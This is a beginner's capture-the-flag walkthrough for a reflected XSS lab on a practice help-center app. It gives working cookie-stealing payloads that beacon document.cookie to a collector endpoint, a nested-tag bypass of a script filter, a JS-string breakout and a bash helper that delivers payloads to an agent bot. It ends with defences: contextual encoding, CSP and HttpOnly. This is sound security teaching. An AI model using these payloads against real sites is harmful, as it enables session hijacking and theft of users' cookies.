# Lab 06 — Reflected XSS · Beginner's Walkthrough

> **App:** "HelpHub", a customer-support help center. Its search page reflects whatever
> you type back into the results HTML. If it doesn't encode your input, your input
> stops being *text* and becomes *code that runs in someone else's browser*.

---

## 1. The idea (in plain words)

**Cross-Site Scripting (XSS)** is when a site takes attacker input and puts it into a
page **without encoding it**, so the browser runs it as HTML/JavaScript.

**Reflected** XSS means the payload isn't stored — it travels *in the request* (here,
the `?q=` URL parameter) and is "reflected" straight back in the response. So the
attack is a **link**: whoever opens your crafted link runs your script *as themselves*.

**Analogy:** you write a note and hand it to a receptionist to read aloud. Normally
they read your words. But if you write *"...and now unlock the front door"* and they
just read whatever's on the paper, your text became a *command*. Output encoding is
the receptionist saying "the customer literally wrote: unlock the front door" —
reading it as text, never obeying it.

**Why it matters here:** you can't see the flag yourself. It lives in a **support
agent's session cookie**. So you craft a malicious search link, get the agent to open
it (HelpHub even has a "Share with Agent" feature), and your script — running in the
agent's browser — steals their cookie and sends it to you.

---

## 2. The key technique

1. **Find the reflection.** Put a marker in `?q=` and view the page source — is your
   input encoded (`&lt;`) or raw (`<`)?
2. **Prove code execution** with `<script>…</script>` (or another vector).
3. **Weaponise:** instead of `alert(1)`, read `document.cookie` and **beacon** it to a
   listener you control. Here that listener is `/collect?c=…`, and you read captured
   data back in the **Agent Monitor** tab (or `GET /api/collected`).
4. **Deliver:** send the link to the agent bot via **Share with Agent** (`POST
   /api/report`). The bot opens same-origin links carrying its flag cookie.

The exfiltration payload used throughout (the agent runs a real browser, so a `fetch`,
an `<img>` beacon, or `XMLHttpRequest` all work — we use `XMLHttpRequest`):

```js
var x=new XMLHttpRequest();
x.open('GET','/collect?c='+encodeURIComponent(document.cookie));
x.send();
```

---

## 3. Setup

- **Browser:** open the lab URL. The **Help Center** search links to
  `GET /search?q=…` — that server-rendered page is the vulnerable surface (the React
  app itself auto-escapes, so it's just the chrome).
- **Terminal:** everything is scriptable.
  ```bash
  URL=http://localhost:PORT       # your instance
  curl -s "$URL/search?q=hello" | grep -i 'results for'
  ```
- **The flag** is the agent's session cookie value (`flag=FLAG{…}`). You never see it
  directly — you steal it via the agent's browser.

Helper to URL-encode a payload and fire the whole chain:

```bash
xss() {  # usage: xss '<payload>'
  enc=$(node -e 'process.stdout.write(encodeURIComponent(process.argv[1]))' "$1")
  curl -s -o /dev/null -X POST "$URL/api/report" \
       -H 'content-type: application/json' --data "{\"url\":\"/search?q=$enc\"}"
  curl -s "$URL/api/collected" | grep -oE 'FLAG\{[^}]+\}' | head -1
}
```

---

## 4. LOW — raw reflection

The query is echoed into the page body with **no encoding at all**.

**Browser way.** Visit:
```
/search?q=<script>new XMLHttpRequest().open('GET','/collect?c='+encodeURIComponent(document.cookie));</script>
```
View source: your `<script>` is right there in the HTML, unescaped. Now go to
**Share with Agent**, paste that `/search?q=…` link, and **Send to agent**. Open
**Agent Monitor** — the agent's cookie (containing the flag) appears.

**Terminal way.**
```bash
xss "<script>var x=new XMLHttpRequest();x.open('GET','/collect?c='+encodeURIComponent(document.cookie));x.send()</script>"
# -> FLAG{...}
```

**What just happened.** The server wrote your text verbatim into HTML. The agent's
browser parsed `<script>` as a real script and ran it *with the agent's cookies*.
`document.cookie` returned `flag=FLAG{…}` (the cookie isn't `HttpOnly`), and your XHR
shipped it to `/collect`.

**Lesson.** Unencoded reflection = instant code execution. The fix is never
"blacklist bad words" — it's **encode output for its context**.

---

## 5. MEDIUM — a `<script>` blacklist (bypassable)

Now the server strips `<script>` / `</script>` tags — but in **one non-recursive
pass**. Everything else is still reflected raw.

A plain `<script>` is removed (try it — Agent Monitor stays empty). But the strip runs
**once** and never re-scans its own output, so **nest** the tags:

```
<scr<script>ipt> … </scr<script>ipt>
```

The filter deletes the inner `<script>`/`</script>`, and the leftover halves join back
into a brand-new, un-filtered `<script>`:

`<scr` + `ipt>`  →  `<script>`

**Terminal way.**
```bash
xss "<scr<script>ipt>var x=new XMLHttpRequest();x.open('GET','/collect?c='+encodeURIComponent(document.cookie));x.send()</scr<script>ipt>"
# -> FLAG{...}
```

**What just happened.** The blacklist assumed one pass is enough. Because it doesn't
loop until the string stops changing, a tag *inside* a tag survives.

**Lesson.** Blacklists are a losing game — attackers have endless encodings and nesting
tricks. Denylisting `<script>` also ignores `<img onerror>`, `<svg onload>`, event
handlers, and dozens more. **Encode, don't blacklist.**

---

## 6. HIGH — encoded body, but a forgotten JS context

Someone finally HTML-encoded the reflection: put `<b>x</b>` in `?q=` and view source —
it's now `&lt;b&gt;x&lt;/b&gt;`. Tag injection in the body is **dead**.

But look further down the source. There's an analytics snippet:

```html
<script>var HELP_QUERY = "YOUR_QUERY_HERE";</script>
```

Your query is dropped **into a JavaScript string** with the body's HTML-encoder — which
does nothing for a **JS string context** (it doesn't escape `"` for JS). So **break out
of the string** and write your own statements:

```
";  <your code>  //
```

The `"` closes the string, `;` ends the statement, your code runs, and `//` comments
out the trailing `";` so the script still parses.

**Terminal way.**
```bash
xss 'x";var q=new XMLHttpRequest();q.open("GET","/collect?c="+encodeURIComponent(document.cookie));q.send();//'
# -> FLAG{...}
```
(Result page source becomes `var HELP_QUERY = "x";var q=new XMLHttpRequest()…;//";` —
your code is now top-level JS.)

**What just happened.** "Encode the output" isn't one rule — it's **context-specific**.
HTML-encoding is correct for the HTML body but useless inside a `<script>` string. The
dev fixed one context and forgot the other. (Compare Lab 03's forgotten *legacy
endpoint* and Lab 05's forgotten *job-title* field — same "you fixed one sink" theme.)

**Lesson.** Every injection context needs its **own** encoding: HTML body, HTML
attribute, JS string, URL, CSS. When you must put data in JS, serialise it safely
(`JSON.stringify`) — never hand-concatenate into a quoted string.

---

## 7. IMPOSSIBLE — why it can't be solved

The secure build does **all** of the following, so there's nothing to detonate:

1. **Contextual output encoding everywhere.** The body is HTML-entity-encoded and the
   query is placed into the analytics script via `JSON.stringify(q)` — a safe JS value.
   No context reflects your input as code. This alone kills the bug.
2. **A strict Content-Security-Policy** (`script-src 'self'; connect-src 'self'; …`).
   Even if a reflection were missed, the browser would refuse to run inline/injected
   scripts and block off-origin beacons. Defense-in-depth.
3. **`HttpOnly` on the session cookie.** Now `document.cookie` can't read the flag from
   JavaScript at all — so cookie theft fails even if script somehow ran.

Try any earlier payload against impossible: the Agent Monitor stays empty.

**The real lesson of the whole lab:** medium and high *still leaked* despite "a
filter" and "encoding the obvious spot." XSS is fixed by **encoding every output for
its exact context** (ideally via a framework that does it for you — React's `{value}`,
auto-escaping templates). CSP and `HttpOnly` are seatbelts, not the fix.

---

## 8. Glossary

- **Reflected XSS** — payload arrives in the request and is echoed into the immediate
  response; delivered as a malicious link.
- **Sink** — the place attacker input reaches a dangerous context (here, HTML output).
- **Output encoding / escaping** — converting `< > " ' &` into harmless entities so the
  browser treats input as text, not markup/code. Must match the **context**.
- **Context** — where the data lands: HTML body, HTML attribute, JS string, URL, CSS.
  Each needs different encoding.
- **Beacon / exfiltration** — sending stolen data out via a request you can read
  (`/collect?c=…` here).
- **`HttpOnly`** — a cookie flag that hides the cookie from `document.cookie` (JS).
- **CSP (Content-Security-Policy)** — a response header restricting what scripts/origins
  the browser will run/contact; blunts XSS even when a bug slips through.
- **Blacklist vs. encoding** — blocking "bad" strings (fragile) vs. neutralising *all*
  output (robust). Always prefer encoding.
